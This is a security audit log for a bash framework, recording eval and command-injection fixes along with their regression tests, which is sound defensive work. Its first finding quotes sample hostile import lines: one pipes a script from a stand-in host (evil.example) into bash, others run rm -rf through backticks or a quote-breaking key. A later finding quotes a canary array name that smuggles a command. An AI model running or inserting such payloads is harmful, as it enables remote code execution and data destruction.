# Security Audit Log — AstraBash

Periodic audit of `eval` usage and shell-injection surface across the runtime
and modules. Each finding is classified as **FIXED**, **BY DESIGN** (API
contract takes command strings from the caller's own script — same trust
domain), or **VALIDATED** (inputs checked before use).

- **Audit 1 — 2026-12-11 (v2.3.3), scope: `runtime/`, `modules/`, `bin/ab`**
- Method: `rg '\beval ' runtime/ modules/ bin/ab` + manual review of every
  hit, tracing where each interpolated value originates.

---

## FIXED — command injection via `ab::store::import` (critical)

**File:** `modules/store/store.sh` — `ab::store::import FILE [STORE]`

The import loop read `KEY=VALUE` lines from a user-provided file and executed:

```bash
eval "ab::store::set \"${key}\" ${value} 0 \"${store}\""
```

File content is untrusted input. Any of these lines **executed arbitrary
commands** during a plain `ab::store::import env_file`:

```bash
TOKEN=$(curl http://evil.example/payload.sh | bash)
LEGACY=`rm -rf /important/data`
INJ_KEY"; rm -rf /important/data =x
```

The first two executed command substitutions / backticks; the third escaped
the quoting via the KEY and injected into the eval string.

**Fix (v2.3.3):** the loop no longer uses eval at all — keys and values are
parsed with parameter expansion, one pair of matching surrounding quotes is
stripped from values, optional `export ` prefixes are handled, and the value
is stored **literally** via `ab::store::set`. Embedded `$(…)`, backticks and
hostile keys are now inert data.

**Regression test:** `tests/modules/test_store.sh` — "Import (no-eval)" section
writes a malicious import file with `$( )`, backticks and a quote-injecting
key, then asserts (a) no side-effect file was created and (b) the payloads
were stored verbatim.

## FIXED — hostile keys re-parsed by the compat layer (high)

**File:** `runtime/compat.sh` — `ab::compat::assoc_get/set/has/unset/keys`

All associative-array access went through `eval "${_arr}[${_key}]=…"` — any
key containing `"`, `$(`, backticks, `]`, `;` or spaces either broke with a
syntax error or executed injected code. Every registry/store/mutex/template
key in the framework flows through this layer, so the primitive itself was
the largest single injection surface.

**Fix (v2.3.3, bash):** all five operations now resolve the array through a
**nameref** (`local -n`) and index it with quoted expansion — keys and values
are never re-parsed as shell syntax. A memoized `_is_assoc` check (one
`declare -p` fork per distinct array name per process) gates the nameref path
so the hot path stays fork-free; the historical eval path remains only as a
fallback for non-associative/undeclared names and for the zsh branch.

**Known limitation (documented, not fixed here):** the zsh branches of
`compat.sh` still use eval. zsh is not available in this development
environment, so any zsh change here would be unverifiable — migrating the
zsh branches to `typeset -n` is recommended in a CI run that has zsh.

## VALIDATED — eval with name validation

- `runtime/autoload.sh` — autoload stub generation. Function names and module
  ids are validated (`^[a-zA-Z_:][a-zA-Z0-9_:]*$`, `^[a-zA-Z_][a-zA-Z0-9_-]*$`)
  before the eval; unsafe names are skipped with a warning. Interpolated
  values are framework-internal.
- `modules/template/template.sh` — context snapshot restore. Values are
  `%q`-quoted by `push_context` (safe to eval-decode). As of v2.3.3 the KEYS
  are additionally validated (`^[A-Za-z_][A-Za-z0-9_.-]*$`); invalid keys are
  skipped with a `[template] WARN` instead of being interpolated into eval.

## BY DESIGN — eval over caller-provided command strings

- `modules/proc/proc.sh` — `ab::proc::run_parallel CMD…` and
  `ab::proc::run_pipeline CMD…`: the API contract is "run these shell command
  strings", mirroring bash itself. Input comes from the calling script (same
  trust domain), not from external files.

## BY DESIGN — eval as value round-trip with %q

- `bin/ab` (5 sites) — manifest metadata loading:
  `eval "$(source manifest.sh; printf 'id=%q; ver=%q; …')"` — the manifest is
  a repo-controlled file and every value is `%q`-quoted before evaluation.

## BY DESIGN — eval for variable-name indirection (call-by-name)

The classic bash idiom for operating on a caller-named array. Names come from
the calling script itself:

- `modules/arr/arr.sh` (~50 sites), `modules/str/str.sh`, `modules/ui/ui.sh`,
  `modules/queue/queue.sh`, `modules/schema/schema.sh`,
  `modules/pipeline/pipeline.sh`
- `runtime/context.sh`, `runtime/compat.sh` (internal registry/counter names)

`modules/str/str.sh` already prefers namerefs (`declare -n`) where possible.

## BY DESIGN — eval for dynamic function wrapping

- `runtime/profiler.sh` — wraps named functions for profiling (names from the
  internal registry).
- `runtime/events.sh` — one-shot sentinel closure per event (internal counter
  name + event id).
- `runtime/error.sh` — `ab::assert` evaluates the caller's condition string
  (that is the API: pass a shell condition).

## FIXED (follow-up round, 2026-12-12)

- `ab::compat::assoc_count` — recommendation 2 of this log implemented: both
  the array NAME and the output VAR are validated (`^[A-Za-z_][A-Za-z0-9_]*$`)
  before any eval. Invalid VAR → stderr warning, count still printed on
  stdout, rc=1. Invalid array name → warning + count 0.
- The legacy eval fallbacks of `assoc_get/set/has/unset/keys` are now gated by
  `ab::compat::_safe_name` / `_safe_key`: a non-identifier array name can
  never reference a variable (its only possible effect was code injection),
  and fallback-path keys are restricted to an inert charset so they cannot
  break out of the eval templates. The bash 4.3+ nameref fast path still
  accepts arbitrary keys — unchanged. New regression suite:
  `tests/runtime/test_compat.sh` (35 assertions, injection attempts proven
  side-effect free).
- `ab::compat::_fallback_eval` wraps every legacy eval in the `set +u` dance:
  bash fires "unbound variable" on `${undeclared[sub]}` even WITH a `:-`
  default, which previously violated the documented "prints empty string"
  contract under `set -euo pipefail`.

## FIXED (follow-up round, 2026-12-13 — Audit 2, scope: `modules/` name-eval + `set -e` batch)

- `ab::queue::to_array` and `ab::pipeline::to_array` — **command injection,
  critical, CONFIRMED EMPIRICALLY.** Both functions interpolated the
  caller-supplied ARRAY_NAME into `eval "${arr_name}=()"` and passed it to
  `read -ra`. During this audit a canary test executed the hostile name
  `x]; touch /tmp/canary; true` against the REAL module and the canary file
  appeared — the injection was live, not theoretical. The previous round's
  compat-layer reasoning applies verbatim: a name that is not a plain
  identifier can never reference a real array, so its only possible effect
  was executing attacker text; a name that failed to parse additionally
  aborted the user's script under `set -e` (eval syntax error rc=2). Both
  functions now gate with `^[A-Za-z_][A-Za-z0-9_]*$` → stderr warning + rc=1.
  Canary-proofed regressions in `tests/modules/test_queue.sh` and
  `tests/modules/test_pipeline.sh`. (Recommendation 1 above is hereby
  partially implemented for `queue` via validation rather than namerefs —
  `read -ra NAME` cannot take a nameref, so the gate is the correct tool.)
- `modules/http` `_ab_http_curl` — bare `raw="$(curl ...)"` aborted the
  user's script under `set -e` on network errors before status bookkeeping;
  rc now propagates explicitly and `_AB_HTTP_LAST_STATUS` always reflects
  curl's `000` convention when no response arrived.
- `modules/http` `download` — `capability::get` returns 1 BY DESIGN with no
  backend; the bare assignment aborted instead of reaching the `*` fallback
  (same class as the five capability fixes of 2026-12-12).
- `modules/task` `reduce` / `throttle` / `wait` / `status` / `exit_code` —
  callback-failure abort, awk rate abort (with awk-program injection surface
  now guarded), and three `[[ -f ]] && var=$(cat ...)` TOCTOU races with
  concurrent task cleanup. All degrade to their documented contracts.

## Recommendations (next runs)

1. Migrate the remaining array-name evals (`arr`, `schema`, `ui`, `queue`) to
   namerefs (`local -n`) where bash ≥ 4.3 semantics suffice.
2. ~~Validate `ab::compat::assoc_count NAME VAR`~~ — DONE 2026-12-12 (see
   FIXED above); the same `_safe_name`/`_safe_key` gates now cover the
   fallback paths of all `assoc_*` helpers.
3. Add a zsh CI job (zsh 5.0+) so the zsh branches of `compat.sh` can be
   hardened and verified; then migrate them to `typeset -n`.
4. Keep this log updated whenever a new `eval` is introduced — the PR checklist
   in CONTRIBUTING should link here.
5. `tests/bench_advanced.sh` is OOM-killed (exit 137) on constrained runners
   late in its run — out of `tests/runner.sh` scope but should be split or
   capped before being wired into CI.
